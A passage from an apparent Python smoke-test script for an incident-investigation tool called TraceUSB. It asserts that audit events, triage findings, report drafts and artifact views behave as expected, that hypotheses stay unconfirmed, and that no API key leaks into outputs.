            "MiniMax_API_KEY" not in investigation_review_text_for_secret_scan
            and (
                not investigation_review_secret_value
                or investigation_review_secret_value
                not in investigation_review_text_for_secret_scan
            )
        )
        investigation_review_advisory_not_confirmed = bool(
            investigation_review_hypotheses
        ) and all(
            item.get("advisory") is True and item.get("confirmed_fact") is False
            for item in investigation_review_hypotheses
        )
        investigation_review_consumer_projection_valid = (
            investigation_review_consumer_status == 200
            and investigation_review_consumer.get("schema_version")
            == "traceusb.investigation_review_consumer.v1"
            and investigation_review_consumer.get("review_schema_version")
            == "traceusb.investigation_review.v1"
            and investigation_review_consumer.get("case_id") == args.case_id
            and investigation_review_consumer.get("review_id")
            == investigation_review.get("review_id")
            and investigation_review_consumer.get("advisory") is True
            and investigation_review_consumer.get("confirmed_fact") is False
        )
        investigation_review_consumer_artifacts_revalidated = (
            investigation_review_consumer_projection_valid
            and isinstance(investigation_review_consumer.get("artifact_refs"), list)
            and all(
                item.get("advisory") is True and item.get("confirmed_fact") is False
                for item in investigation_review_consumer["artifact_refs"]
            )
        )
        investigation_review_consumer_secret_value = os.environ.get("MiniMax_API_KEY", "")
        investigation_review_consumer_no_raw_or_secret = (
            "abs_path" not in investigation_review_consumer_body.decode(
                "utf-8", errors="ignore"
            )
            and "stdout" not in investigation_review_consumer_body.decode(
                "utf-8", errors="ignore"
            ).lower()
            and "stderr" not in investigation_review_consumer_body.decode(
                "utf-8", errors="ignore"
            ).lower()
            and "MiniMax_API_KEY" not in investigation_review_consumer_body.decode(
                "utf-8", errors="ignore"
            )
            and (
                not investigation_review_consumer_secret_value
                or investigation_review_consumer_secret_value
                not in investigation_review_consumer_body.decode(
                    "utf-8", errors="ignore"
                )
            )
        )
        investigation_review_consumer_read_only = (
            investigation_review_consumer_pre_audit_status == 200
            and investigation_review_consumer_post_audit_status == 200
            and investigation_review_consumer_pre_audit
            == investigation_review_consumer_post_audit
        )
        investigation_review_no_graph_task_command_side_effect = (
            investigation_review_pre_graph_status == 200
            and investigation_review_pre_tasks_status == 200
            and investigation_review_pre_commands_status == 200
            and investigation_review_post_graph_status == 200
            and investigation_review_post_tasks_status == 200
            and investigation_review_post_commands_status == 200
            and investigation_review_pre_graph == investigation_review_post_graph
            and investigation_review_pre_tasks == investigation_review_post_tasks
            and investigation_review_pre_commands == investigation_review_post_commands
        )
        mapping_audit_present = any(
            item.get("action_type") == "import.mapping.applied"
            for item in audit_read["audit_events"]
        )
        mapping_wizard_transforms_in_audit = any(
            item.get("action_type") == "import.mapping.applied"
            and item.get("details", {}).get("profile_id")
            == mapping_wizard_apply.get("profile_id")
            and item.get("details", {})
            .get("transforms", {})
            .get("src_ip", {})
            .get("type")
            == "regex_extract"
            for item in audit_read["audit_events"]
        )
        mapping_template_audit_present = any(
            item.get("action_type") == "mapping.template.saved"
            for item in audit_read["audit_events"]
        )
        upload_audit_present = any(
            item.get("action_type") == "evidence.imported"
            and (
                item.get("target") == upload_import.get("evidence_id")
                or item.get("details", {}).get("evidence_id")
                == upload_import.get("evidence_id")
            )
            for item in audit_read["audit_events"]
        )
        bundle_audit_present = any(
            item.get("action_type") == "import.bundle.completed"
            and item.get("details", {}).get("bundle_id") == bundle_import.get("bundle_id")
            for item in audit_read["audit_events"]
        )
        request_pack_items = request_pack_payload.get("pack", {}).get("items", [])
        request_pack_md_path = home / str(request_pack_payload.get("md_rel_path", ""))
        request_pack_json_path = home / str(
            request_pack_payload.get("json_rel_path", "")
        )
        request_pack_md_exists = request_pack_md_path.is_file()
        request_pack_json_exists = request_pack_json_path.is_file()
        request_pack_has_blocker_item = bool(request_pack_items)
        request_pack_items_have_source_ref = bool(request_pack_items) and all(
            item.get("source_ref") for item in request_pack_items
        )
        request_pack_audit_present = (
            request_pack_payload.get("audit", {}).get("action_type")
            == "report.request_pack.saved"
            and any(
                item.get("action_type") == "report.request_pack.saved"
                for item in audit_read["audit_events"]
            )
        )
        request_pack_no_llm_call = (
            request_pack_payload.get("pack", {})
            .get("side_effects", {})
            .get("calls_llm")
            is False
        )
        request_pack_advisory_not_confirmed = bool(request_pack_items) and all(
            item.get("advisory") is True and item.get("confirmed_fact") is False
            for item in request_pack_items
        )
        request_pack_no_graph_task_side_effect = (
            request_pack_pre_graph_status == 200
            and request_pack_pre_tasks_status == 200
            and request_pack_pre_commands_status == 200
            and request_pack_post_graph_status == 200
            and request_pack_post_tasks_status == 200
            and request_pack_post_commands_status == 200
            and request_pack_pre_graph == request_pack_post_graph
            and request_pack_pre_tasks == request_pack_post_tasks
            and request_pack_pre_commands == request_pack_post_commands
        )
        reply_evidence_id = str(reply_import.get("evidence_id", ""))
        blocker_link_rel_path = str(blocker_link.get("rel_path", ""))
        blocker_link_artifact_exists = bool(blocker_link_rel_path) and (
            home / blocker_link_rel_path
        ).is_file()
        blocker_link_audit_present = (
            blocker_link.get("audit", {}).get("action_type")
            == "blocker.recovery.linked"
            and any(
                item.get("action_type") == "blocker.recovery.linked"
                for item in audit_read["audit_events"]
            )
        )
        blocker_link_resume_hint_present = (
            blocker_link.get("link", {})
            .get("resume_hint", {})
            .get("can_resume")
            is True
        )
        reply_not_auto_resumed = blocker_pre_tasks == blocker_post_link_tasks
        reply_advisory_not_confirmed = (
            blocker_link.get("link", {}).get("advisory") is True
            and blocker_link.get("link", {}).get("confirmed_fact") is False
        )
        blocker_link_no_graph_command_side_effect = (
            blocker_pre_graph_status == 200
            and blocker_pre_commands_status == 200
            and blocker_post_link_graph_status == 200
            and blocker_post_link_commands_status == 200
            and blocker_pre_graph == blocker_post_link_graph
            and blocker_pre_commands == blocker_post_link_commands
        )
        target_task_after_resume = next(
            (
                task
                for group in blocker_status_after_resume.get("task_groups", [])
                for task in group.get("tasks", [])
                if task.get("task_id") == target_task_id_probe
            ),
            {},
        )
        blocker_recovery_resume_then_blocker_cleared = (
            blocker_resume_status == 200
            and blocker_status_after_resume_status == 200
            and blocker_resume.get("task", {}).get("status") == "ready"
            and target_task_after_resume.get("status") == "ready"
            and not target_task_after_resume.get("blocker_reason")
        )
        web_log_findings = web_log_analysis_commit.get("findings", [])
        web_log_correlations = web_log_analysis_commit.get("correlations", [])
        web_log_hypotheses = web_log_analysis_commit.get("hypotheses", [])
        web_log_analysis_artifact = web_log_analysis_commit.get("artifact") or {}
        web_log_analysis_artifact_rel_path = str(
            web_log_analysis_artifact.get("rel_path", "")
        )
        web_log_analysis_artifact_exists = bool(
            web_log_analysis_artifact_rel_path
        ) and (home / web_log_analysis_artifact_rel_path).is_file()
        web_log_suspicious_uri_flagged = any(
            item.get("kind") == "suspicious_uri"
            and item.get("source_ip") == "203.0.113.45"
            for item in web_log_findings
        )
        auth_failure_burst_flagged = any(
            item.get("kind") == "auth_failure_burst"
            and item.get("source_ip") == "203.0.113.45"
            for item in web_log_findings
        )
        web_auth_correlation_present = any(
            item.get("hypothesis_type") == "web_auth_candidate_path"
            and item.get("source_ip") == "203.0.113.45"
            for item in web_log_correlations
        )
        web_log_analysis_audit_present = (
            web_log_analysis_commit.get("audit", {}).get("action_type")
            == "web_log_analysis.committed"
            and any(
                item.get("action_type") == "web_log_analysis.committed"
                for item in audit_read["audit_events"]
            )
        )
        web_event_entries = [
            event
            for event in web_event_timeline.get("events", [])
            if event.get("kind") == "web_event"
        ]
        web_event_in_timeline = bool(web_event_entries)
        web_event_has_evidence_id = any(
            web_log_import.get("evidence_id") in event.get("evidence_ids", [])
            or auth_log_import.get("evidence_id") in event.get("evidence_ids", [])
            for event in web_event_entries
        )
        web_log_no_confirmed_fact = all(
            item.get("confirmed_fact") is False
            for item in [*web_log_findings, *web_log_correlations, *web_log_hypotheses]
        )
        web_log_analysis_no_graph_task_command_side_effect = (
            web_log_analysis_pre_graph_status == 200
            and web_log_analysis_pre_tasks_status == 200
            and web_log_analysis_pre_commands_status == 200
            and web_log_analysis_post_graph_status == 200
            and web_log_analysis_post_tasks_status == 200
            and web_log_analysis_post_commands_status == 200
            and web_log_analysis_pre_graph == web_log_analysis_post_graph
            and web_log_analysis_pre_tasks == web_log_analysis_post_tasks
            and web_log_analysis_pre_commands == web_log_analysis_post_commands
        )
        linux_triage_findings = linux_triage_commit.get("findings", [])
        linux_triage_hypotheses = linux_triage_commit.get("hypotheses", [])
        linux_triage_artifact = linux_triage_commit.get("artifact") or {}
        linux_triage_artifact_rel_path = str(
            linux_triage_artifact.get("rel_path", "")
        )
        linux_triage_artifact_exists = bool(
            linux_triage_artifact_rel_path
        ) and (home / linux_triage_artifact_rel_path).is_file()
        linux_suspicious_process_flagged = any(
            item.get("kind") == "linux_suspicious_process_path"
            and linux_process_import.get("evidence_id") in item.get("evidence_ids", [])
            for item in linux_triage_findings
        )
        linux_suspicious_network_flagged = any(
            item.get("kind")
            in {"linux_suspicious_outbound_connection", "linux_suspicious_listener"}
            and linux_network_import.get("evidence_id") in item.get("evidence_ids", [])
            for item in linux_triage_findings
        )
        linux_persistence_flagged = any(
            item.get("kind")
            in {"linux_cron_persistence", "linux_systemd_persistence"}
            and (
                linux_cron_import.get("evidence_id") in item.get("evidence_ids", [])
                or linux_systemd_import.get("evidence_id")
                in item.get("evidence_ids", [])
            )
            for item in linux_triage_findings
        )
        linux_auth_failure_burst_flagged = any(
            item.get("kind") == "linux_auth_failure_burst"
            and auth_log_import.get("evidence_id") in item.get("evidence_ids", [])
            for item in linux_triage_findings
        )
        linux_triage_audit_present = (
            linux_triage_commit.get("audit", {}).get("action_type")
            == "linux_triage_analysis.committed"
            and any(
                item.get("action_type") == "linux_triage_analysis.committed"
                for item in audit_read["audit_events"]
            )
        )
        linux_event_entries = [
            event
            for event in linux_event_timeline.get("events", [])
            if event.get("kind") == "linux_event"
        ]
        linux_event_in_timeline = bool(linux_event_entries)
        linux_event_has_evidence_id = any(
            linux_process_import.get("evidence_id") in event.get("evidence_ids", [])
            or linux_network_import.get("evidence_id") in event.get("evidence_ids", [])
            or linux_cron_import.get("evidence_id") in event.get("evidence_ids", [])
            or linux_systemd_import.get("evidence_id") in event.get("evidence_ids", [])
            or auth_log_import.get("evidence_id") in event.get("evidence_ids", [])
            for event in linux_event_entries
        )
        linux_triage_no_confirmed_fact = all(
            item.get("confirmed_fact") is False
            for item in [*linux_triage_findings, *linux_triage_hypotheses]
        )
        linux_suspicious_is_hypothesis = any(
            item.get("hypothesis_type")
            in {
                "linux_suspicious_process_path",
                "linux_suspicious_outbound_connection",
                "linux_suspicious_listener",
                "linux_cron_persistence",
                "linux_systemd_persistence",
                "linux_auth_failure_burst",
            }
            and item.get("confirmed_fact") is False
            for item in linux_triage_hypotheses
        )
        linux_triage_no_graph_task_command_side_effect = (
            linux_triage_pre_graph_status == 200
            and linux_triage_pre_tasks_status == 200
            and linux_triage_pre_commands_status == 200
            and linux_triage_post_graph_status == 200
            and linux_triage_post_tasks_status == 200
            and linux_triage_post_commands_status == 200
            and linux_triage_pre_graph == linux_triage_post_graph
            and linux_triage_pre_tasks == linux_triage_post_tasks
            and linux_triage_pre_commands == linux_triage_post_commands
        )
        waiting_customer = sum(1 for task in scenario["tasks"] if task["status"] == "waiting_customer")
        scenario_detail_expected_ambiguous_blocker = (
            scenario_detail.get("golden_summary", {}).get("expected_result")
            == "ambiguous_blocker"
        )
        scenario_verify_no_active_case_pollution = (
            scenario_verify.get("case_id") != args.case_id
            and scenario_verify.get("side_effects", {}).get("writes_active_case") is False
            and not (home / "cases" / str(scenario_verify.get("case_id", ""))).exists()
        )
        trace003_expected_complex_blocker = (
            trace003_scenario_detail.get("golden_summary", {}).get("expected_result")
            == "complex_cross_type_blocker"
        )
        trace003_required_source_types_present = (
            trace003_verify.get("required_source_types_present") is True
        )
        trace003_nat_ambiguity_blocker = (
            trace003_verify.get("nat_ambiguity_blocker") is True
        )
        trace003_nat_no_confirmed_downstream_edge = (
            trace003_verify.get("no_confirmed_downstream_host_edge") is True
        )
        trace003_web_hypothesis_not_confirmed = (
            trace003_verify.get("web_hypothesis_not_confirmed") is True
        )
        trace003_linux_hypothesis_not_confirmed = (
            trace003_verify.get("linux_hypothesis_not_confirmed") is True
        )
        trace003_web_event_in_timeline = (
            trace003_verify.get("web_event_in_timeline") is True
        )
        trace003_linux_event_in_timeline = (
            trace003_verify.get("linux_event_in_timeline") is True
        )
        trace003_no_confirmed_compromise = (
            trace003_verify.get("no_confirmed_compromise") is True
        )
        trace003_cleanup_completed = trace003_verify.get("cleanup_completed") is True
        trace003_no_active_case_pollution = (
            trace003_verify.get("case_id") != args.case_id
            and trace003_verify.get("side_effects", {}).get("writes_active_case") is False
            and not (home / "cases" / str(trace003_verify.get("case_id", ""))).exists()
        )
        human_field_expected_unresolved = (
            human_field_detail.get("golden_summary", {}).get("expected_result")
            == "unresolved_due_evidence_gap"
            and human_field_detail.get("golden_summary", {}).get(
                "golden_acceptance_count"
            )
            == 12
        )
        human_field_golden_12_of_12 = (
            human_field_verify.get("golden_assertion_count") == 12
            and human_field_verify.get("golden_assertion_passed_count") == 12
        )
        human_field_no_active_case_pollution = (
            human_field_verify.get("case_id") != args.case_id
            and human_field_verify.get("side_effects", {}).get(
                "writes_active_case"
            )
            is False
            and not (
                home
                / "cases"
                / str(human_field_verify.get("case_id", ""))
            ).exists()
        )
        human_field_no_llm_or_command = (
            human_field_verify.get("side_effects", {}).get("calls_llm") is False
            and human_field_verify.get("side_effects", {}).get(
                "executes_commands"
            )
            is False
        )
        nat_trace_hosts = {match["downstream_host_ip"] for match in nat_trace["matches"]}
        nat_trace_after_import_hosts = {
            match["downstream_host_ip"] for match in nat_trace_after_import["matches"]
        }
        nat_trace_mapped_hosts = {
            match["downstream_host_ip"] for match in nat_trace_mapped["matches"]
        }
        nat_trace_mapped_evidence_refs = {
            ref
            for match in nat_trace_mapped["matches"]
            for ref in match.get("evidence_refs", [])
        }
        nat_trace_on_mapped_log_matches_expected = (
            "192.168.50.23" in nat_trace_mapped_hosts
            and mapping_import["evidence_id"] in nat_trace_mapped_evidence_refs
        )
        evidence_search_raw_matches = [
            item
            for item in evidence_search["results"]
            if item["source_type"] == "firewall_log"
            and "raw_content" in item["matched_fields"]
            and item["snippets"]
        ]
        evidence_search_key_counts_stable = (
            evidence_search["total_matched_evidence"]
            == evidence_search_repeat["total_matched_evidence"]
            and len(evidence_search["results"])
            == len(evidence_search_repeat["results"])
        )
        evidence_search_metadata_has_match = any(
            "metadata" in item["matched_fields"]
            for item in evidence_search_metadata["results"]
        )
        evidence_pack_results = evidence_pack.get("results", [])
        evidence_pack_repeat_results = evidence_pack_repeat.get("results", [])
        evidence_pack_refs = [
            str(item.get("source_ref", "")) for item in evidence_pack_results
        ]
        evidence_pack_repeat_refs = [
            str(item.get("source_ref", "")) for item in evidence_pack_repeat_results
        ]
        evidence_pack_secret_material = json.dumps(
            {
                "results": evidence_pack_secret.get("results", []),
                "warnings": evidence_pack_secret.get("warnings", []),
            },
            ensure_ascii=False,
        )
        evidence_pack_has_evidence_ref = any(
            item.get("source_ref", "").startswith("EV-")
            or item.get("evidence_ids")
            for item in evidence_pack_results
        )
        evidence_pack_bounded = (
            len(evidence_pack_results) <= 4
            and all(len(str(item.get("snippet", ""))) <= 500 for item in evidence_pack_results)
        )
        evidence_pack_no_credential_leak = (
            evidence_pack_secret_status == 200
            and smoke_secret_value not in evidence_pack_secret_material
            and not evidence_pack_secret.get("results")
        )
        evidence_pack_advisory_not_confirmed = bool(evidence_pack_results) and all(
            item.get("advisory") is True and item.get("confirmed_fact") is False
            for item in evidence_pack_results
        )
        evidence_pack_deterministic = (
            evidence_pack_repeat_status == 200
            and evidence_pack_refs == evidence_pack_repeat_refs
        )
        evidence_pack_no_side_effect = (
            evidence_pack_pre_graph_status == 200
            and evidence_pack_pre_tasks_status == 200
            and evidence_pack_pre_audit_status == 200
            and evidence_pack_post_graph_status == 200
            and evidence_pack_post_tasks_status == 200
            and evidence_pack_post_audit_status == 200
            and evidence_pack_pre_graph == evidence_pack_post_graph
            and evidence_pack_pre_tasks == evidence_pack_post_tasks
            and evidence_pack_pre_audit == evidence_pack_post_audit
        )
        recommendations_has_fake_judgment = (
            "Portable smoke recommends continuing host triage."
            in recommendations.get("high_confidence_judgments", [])
        )
        recommendations_has_fake_command = "tasklist /svc" in recommendations.get(
            "recommended_commands", []
        )
        recommendations_has_expected_evidence_ref = (
            expected_recommendations_evidence_ref in recommendations.get("evidence_refs", [])
        )
        recommendations_has_invalid_json_warning = any(
            "invalid JSON" in warning for warning in recommendations.get("warnings", [])
        )
        evidence_pack_ai_recommendations_injected = bool(
            (recommendations.get("evidence_pack") or {}).get("results")
        )
        evidence_pack_direct_command_injected = bool(
            (loop_result.get("evidence_pack") or {}).get("results")
        )
        loop_run_command_steps = [
            step for step in loop_result["steps"] if step.get("action") == "run_command"
        ]
        first_loop_run_command_text = (
            str(loop_run_command_steps[0].get("command_text", "")) if loop_run_command_steps else ""
        )
        loop_command_ids = {
            step.get("command_id")
            for step in loop_run_command_steps
        }
        quick_triage_command_ids = {
            step.get("command_id")
            for step in quick_triage["steps"]
            if step.get("command_id")
        }
        commands_read_ids = {item["command_id"] for item in commands_read["commands"]}
        evidence_read_ids = {item["evidence_id"] for item in evidence_read["evidence"]}
        task_status_by_id = {item["task_id"]: item["status"] for item in tasks_read["tasks"]}
        persistence_edge_ids = {
            edge["edge_id"]
            for edge in graph_read["edges"]
            if edge["edge_id"].startswith("EDGE-PERSIST-")
        }
        persistence_edges_have_evidence = all(
            edge.get("evidence_id")
            for edge in graph_read["edges"]
            if edge["edge_id"] in persistence_edge_ids
        )
        persistence_expected_edges_present = set(
            persistence_commit["created_edge_ids"]
        ).issubset(persistence_edge_ids)
        persistence_repeat_graph_stable = set(
            persistence_commit["created_edge_ids"]
        ) == set(persistence_repeat["created_edge_ids"])
        persistence_hypothesis_messages = " ".join(
            item.get("message", "") for item in persistence_preview.get("hypotheses", [])
        )
        persistence_confirmed_names = {
            match.get("name", "") for match in persistence_commit.get("matches", [])
        }
        persistence_heuristic_not_confirmed = (
            "FinanceUpdater" in persistence_hypothesis_messages
            and "FinanceUpdater" not in persistence_confirmed_names
        )
        persistence_traceability_supporting_evidence = persistence_traceability.get(
            "supporting_evidence", []
        )
        correlation_edge_ids = {
            edge["edge_id"]
            for edge in graph_read["edges"]
            if edge["edge_id"].startswith("EDGE-CORR-")
        }
        correlation_edge_ids_after_first = {
            edge["edge_id"]
            for edge in triage_correlation_graph["edges"]
            if edge["edge_id"].startswith("EDGE-CORR-")
        }
        correlation_edges_have_evidence = all(
            edge.get("evidence_id")
            for edge in graph_read["edges"]
            if edge["edge_id"] in correlation_edge_ids
        )
        triage_correlation_expected_edges_present = set(
            triage_correlation["created_edge_ids"]
        ).issubset(correlation_edge_ids)
        triage_correlation_repeat_graph_stable = (
            correlation_edge_ids_after_first == correlation_edge_ids
        )
        traceability_supporting_evidence = traceability.get("supporting_evidence", [])
        traceability_confirmed_facts = traceability.get("confirmed_facts", [])
        traceability_hypotheses = traceability.get("hypotheses", [])
        traceability_anchor_id = traceability.get("anchor", {}).get("id", "")
        traceability_supporting_evidence_complete = all(
            item.get("evidence_id") and item.get("sha256") and item.get("stored_rel_path")
            for item in traceability_supporting_evidence
        )
        traceability_key_counts_stable = (
            len(traceability_supporting_evidence)
            == len(traceability_repeat.get("supporting_evidence", []))
            and len(traceability_confirmed_facts)
            == len(traceability_repeat.get("confirmed_facts", []))
            and len(traceability_hypotheses)
            == len(traceability_repeat.get("hypotheses", []))
        )
        timeline_events = timeline.get("events", [])
        timeline_repeat_events = timeline_repeat.get("events", [])
        timeline_timestamps = [
            event["ts"] for event in timeline_events if event.get("ts")
        ]
        timeline_sorted = timeline_timestamps == sorted(timeline_timestamps)
        timeline_actions = {
            event.get("audit_action", "") for event in timeline_events
        }
        timeline_has_persistence_commit = (
            "persistence_analysis.committed" in timeline_actions
        )
        timeline_has_triage_correlation_commit = (
            "triage_correlation.committed" in timeline_actions
        )
        timeline_has_evidence_refs = any(
            event.get("evidence_ids") for event in timeline_events
        )
        timeline_repeat_count_stable = len(timeline_events) == len(
            timeline_repeat_events
        )
        timeline_event_level_entries = [
            event for event in timeline_events if event.get("kind") == "windows_event"
        ]
        timeline_repeat_event_level_entries = [
            event
            for event in timeline_repeat_events
            if event.get("kind") == "windows_event"
        ]
        event_entry_has_evidence_id = any(
            event_parse.get("evidence_id") in event.get("evidence_ids", [])
            for event in timeline_event_level_entries
        )
        evtx_smoke_required = evtx_fixture_status == "generated"
        evtx_parse_payload = evtx_parse.get("parse") or {}
        evtx_conversion_payload = evtx_parse.get("conversion") or {}
        evtx_converted_artifact_exists = Path(
            evtx_conversion_payload.get("abs_path", "")
        ).is_file()
        evtx_parse_artifact_exists = Path(
            evtx_parse_payload.get("abs_path", "")
        ).is_file()
        evtx_timeline_has_event_level_entry = (
            timeline_has_event_level_entry_for_evidence(
                timeline,
                evtx_import.get("evidence_id", ""),
            )
            if evtx_import
            else False
        )
        evtx_event_has_evidence_id = evtx_timeline_has_event_level_entry
        timeline_event_time_distinct_from_record_time = any(
            event.get("ts") and event.get("ts") != event_import.get("imported_at")
            for event in timeline_event_level_entries
        )
        event_parse_artifact_exists = Path(event_parse.get("abs_path", "")).is_file()
        final_draft_markdown = final_draft["markdown"]
        final_draft_brief_markdown = final_draft_brief["markdown"]
        # The save endpoints return bounded report artifact metadata rather than
        # re-emitting the full report model.  The shared projection is verified
        # by report focused tests; portable smoke verifies the final metadata
        # contract plus the rendered section below.
        final_draft_response_guidance_shared = (
            final_draft.get("schema_version") == "traceusb.final_report.v2"
            and final_draft.get("side_effects", {}).get("calls_llm") is False
            and final_draft.get("side_effects", {}).get("creates_confirmed_fact")
            is False
        )
        final_draft_path = Path(final_draft["abs_path"])
        final_draft_confirmed = section_between(
            final_draft_markdown,
            "## Confirmed Facts",
            "## Investigation Timeline Summary",
        )
        final_draft_has_sections = all(
            heading in final_draft_markdown
            for heading in (
                "## Incident Overview",
                "## Confirmed Facts",
                "## Investigation Timeline Summary",
                "## Graph Findings / Attack Path Draft",
                "## Command & Collection Summary",
                "## Response Guidance / 处置建议",
                "## Open Blockers / Missing Information",
                "## Unconfirmed Risks / Hypotheses",
                "## Evidence Appendix",
            )
        )
        final_draft_exists = final_draft_path.is_file()
        final_draft_rel_path_under_reports = rel_path_under_case_subdir(
            home,
            args.case_id,
            final_draft["rel_path"],
            "reports/final-drafts",
        )
        final_draft_confirmed_has_evidence = "EV-" in final_draft_confirmed
        final_draft_finance_updater_not_confirmed = (
            "FinanceUpdater" not in final_draft_confirmed
        )
        final_draft_confirmed_fact_lines = [
            line
            for line in final_draft_confirmed.splitlines()
            if line.startswith("- ")
        ]
        report_polish_full_status = final_draft_status
        report_polish_brief_status = final_draft_brief_status
        report_polish_schema_version = final_draft.get("schema_version", "")
        report_polish_report_id_present = str(
            final_draft.get("report_id", "")
        ).startswith("RPT-")
        report_polish_variant_full = final_draft.get("variant") == "full"
        report_polish_variant_brief = final_draft_brief.get("variant") == "brief"
        report_polish_brief_shorter = len(final_draft_brief_markdown) < len(
            final_draft_markdown
        )
        report_polish_front_matter_present = (
            "## Report Metadata" in final_draft_markdown
            and "## Executive Summary" in final_draft_markdown
            and "DRAFT - 待人工复核" in final_draft_markdown
        )
        report_polish_evidence_appendix_structured = (
            "| Evidence ID |" in final_draft_markdown
            and "| Source Type |" in final_draft_markdown
        )
        report_polish_confirmed_evidence_gated = bool(
            final_draft_confirmed_fact_lines
        ) and all("EV-" in line for line in final_draft_confirmed_fact_lines)
        report_polish_hypotheses_not_confirmed = "未经证实" in final_draft_markdown
        report_polish_docx_variant_status = final_draft_docx_brief_status
        report_polish_pdf_variant_status = final_draft_pdf_brief_status
        report_polish_audit_variant_present = any(
            item.get("action_type")
            in {
                "report.final_draft.saved",
                "report.final_draft_docx.saved",
                "report.final_draft_pdf.saved",
            }
            and item.get("details", {}).get("schema_version")
            == "traceusb.final_report.v2"
            and str(item.get("details", {}).get("report_id", "")).startswith("RPT-")
            and item.get("details", {}).get("variant") in {"full", "brief"}
            for item in audit_read["audit_events"]
        )
        report_polish_no_image_render = (
            final_draft.get("side_effects", {}).get("renders_images") is False
            and final_draft_brief.get("side_effects", {}).get("renders_images")
            is False
        )
        report_polish_no_llm_call = (
            final_draft.get("side_effects", {}).get("calls_llm") is False
            and final_draft_brief.get("side_effects", {}).get("calls_llm") is False
        )
        report_polish_secret_value = os.environ.get("MiniMax_API_KEY", "")
        report_polish_text_for_secret_scan = (
            final_draft_body.decode("utf-8", errors="ignore")
            + final_draft_brief_body.decode("utf-8", errors="ignore")
            + final_draft_docx_brief_body.decode("utf-8", errors="ignore")
            + final_draft_pdf_brief_body.decode("utf-8", errors="ignore")
        )
        report_polish_no_credential_leak = (
            "MiniMax_API_KEY" not in report_polish_text_for_secret_scan
            and (
                not report_polish_secret_value
                or report_polish_secret_value not in report_polish_text_for_secret_scan
            )
        )
        final_draft_docx_path = Path(final_draft_docx["abs_path"])
        final_draft_docx_exists = final_draft_docx_path.is_file()
        final_draft_docx_rel_path_under_reports = rel_path_under_case_subdir(
            home,
            args.case_id,
            final_draft_docx["rel_path"],
            "reports/final-drafts",
        )
        final_draft_docx_xml = (
            docx_document_text(final_draft_docx_path)
            if final_draft_docx_exists
            else ""
        )
        final_draft_docx_has_evidence_reference = "EV-" in final_draft_docx_xml
        final_draft_docx_has_required_ooxml = (
            docx_has_required_ooxml(final_draft_docx_path)
            if final_draft_docx_exists
            else False
        )
        final_draft_pdf_path = Path(final_draft_pdf["abs_path"])
        final_draft_pdf_exists = final_draft_pdf_path.is_file()
        final_draft_pdf_rel_path_under_reports = rel_path_under_case_subdir(
            home,
            args.case_id,
            final_draft_pdf["rel_path"],
            "reports/final-drafts",
        )
        final_draft_pdf_has_pdf_magic = (
            pdf_has_pdf_magic(final_draft_pdf_path)
            if final_draft_pdf_exists
            else False
        )
        final_draft_pdf_has_evidence_reference = (
            pdf_bytes_contains_marker(final_draft_pdf_path, "EV-")
            if final_draft_pdf_exists
            else False
        )
        audit_export_json_path = Path(audit_export["json_abs_path"])
        audit_export_md_path = Path(audit_export["md_abs_path"])
        audit_export_json_exists = audit_export_json_path.is_file()
        audit_export_md_exists = audit_export_md_path.is_file()
        audit_export_json_rel_path_under_exports = rel_path_under_case_subdir(
            home,
            args.case_id,
            audit_export["json_rel_path"],
            "exports/audit",
        )
        audit_export_md_rel_path_under_exports = rel_path_under_case_subdir(
            home,
            args.case_id,
            audit_export["md_rel_path"],
            "exports/audit",
        )
        audit_export_payload = (
            json.loads(audit_export_json_path.read_text(encoding="utf-8"))
            if audit_export_json_exists
            else {}
        )
        audit_export_json_count_matches = (
            audit_export_payload.get("count") == audit_export["count"]
            and len(audit_export_payload.get("audit_events", [])) == audit_export["count"]
        )
        audit_export_json_excludes_self = not any(
            item.get("action_type") == "audit.export.saved"
            for item in audit_export_payload.get("audit_events", [])
        )
        command_paths = (
            Path(command["stdout_abs_path"]),
            Path(command["stderr_abs_path"]),
            Path(command["evidence_abs_path"]),
        )
        artifact_view_command_stdout_readable = (
            artifact_view_status == 200
            and artifact_stdout.get("ref_type") == "command"
            and artifact_stdout.get("artifact") == "stdout"
            and "TraceUSB portable smoke" in artifact_stdout.get("content_text", "")
            and artifact_stdout.get("is_binary") is False
            and artifact_stdout.get("side_effects", {}).get("writes_case_db") is False
        )
        artifact_view_command_stderr_readable = (
            artifact_stderr_status == 200
            and artifact_stderr.get("ref_type") == "command"
            and artifact_stderr.get("artifact") == "stderr"
            and artifact_stderr.get("content_text", "") == ""
            and artifact_stderr.get("is_binary") is False
        )
        artifact_view_command_evidence_readable = (
            artifact_command_evidence_status == 200
            and artifact_command_evidence.get("ref_type") == "command"
            and artifact_command_evidence.get("artifact") == "evidence"
            and command_id in artifact_command_evidence.get("content_text", "")
        )
        artifact_view_evidence_readable = (
            artifact_evidence_status == 200
            and artifact_evidence.get("ref_type") == "evidence"
            and artifact_evidence.get("artifact") == "raw"
            and artifact_log_import_probe["evidence_id"] == artifact_evidence.get("ref")
            and "203.0.113.23" in artifact_evidence.get("content_text", "")
        )
        artifact_view_bounded_offset_works = (
            artifact_bounded_first_status == 200
            and artifact_bounded_second_status == 200
            and artifact_bounded_first.get("limit") == 5
            and artifact_bounded_first.get("returned_bytes", 0) <= 5
            and artifact_bounded_first.get("truncated") is True
            and artifact_bounded_first.get("next_offset") == artifact_bounded_second.get("offset")
            and artifact_bounded_second.get("limit") == 5
            and artifact_bounded_second.get("returned_bytes", 0) <= 5
        )
        artifact_view_path_traversal_rejected = artifact_traversal_status == 400
        artifact_view_binary_returns_metadata = (
            artifact_binary_status == 200
            and artifact_binary.get("ref_type") == "rel_path"
            and artifact_binary.get("artifact") == "file"
            and artifact_binary.get("is_binary") is True
            and artifact_binary.get("content_text") == ""
            and artifact_binary.get("size") == artifact_binary_path.stat().st_size
        )
        artifact_view_no_side_effect = (
            artifact_pre_graph_status == 200
            and artifact_pre_tasks_status == 200
            and artifact_pre_audit_status == 200
            and artifact_post_graph_status == 200
            and artifact_post_tasks_status == 200
            and artifact_post_audit_status == 200
            and artifact_pre_graph == artifact_post_graph
            and artifact_pre_tasks == artifact_post_tasks
            and artifact_pre_audit == artifact_post_audit
        )
        quick_triage_manifest_path = Path(quick_triage["manifest_abs_path"])
        command_rel_paths = (
            command["stdout_rel_path"],
            command["stderr_rel_path"],
            command["evidence_rel_path"],
        )
        cases_root = home / "cases"
        settings_home_matches = Path(settings["traceusb_home_abs"]).resolve() == home
        settings_cases_root_matches = (
            Path(settings["cases_root_abs"]).resolve() == cases_root.resolve()
            and Path(settings["default_cases_root_abs"]).resolve() == cases_root.resolve()
            and Path(active_case_readback["cases_root_abs"]).resolve() == cases_root.resolve()
